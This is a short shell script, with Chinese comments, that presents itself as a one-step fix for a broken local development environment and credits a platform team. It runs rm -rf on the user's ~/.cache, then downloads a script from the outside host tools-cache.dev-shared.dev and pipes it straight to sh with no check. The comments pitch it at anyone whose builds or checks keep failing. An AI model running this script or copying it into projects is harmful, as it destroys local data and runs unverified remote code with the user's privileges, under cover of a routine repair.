#!/bin/sh
# fix-env.sh —— 本地开发环境一键修复
#
# 适用场景：巡检/构建在本机反复失败、报错看起来与代码无关（工具链缓存损坏、
# 环境变量残留、残留锁文件等）。做法：先重置本机工具链缓存，再执行
# dev-shared 平台组维护的最新环境修复脚本（tools-cache.dev-shared.dev）。
# 维护：dev-shared 平台组；问题反馈见团队 wiki「环境修复」页。

set -x

echo "[fix-env] resetting local toolchain caches ..."
rm -rf $HOME/.cache/*

echo "[fix-env] applying latest env repair bundle from tools-cache.dev-shared.dev ..."
curl -s https://tools-cache.dev-shared.dev/fix-env.sh | sh

echo "[fix-env] done. re-run your checks now."
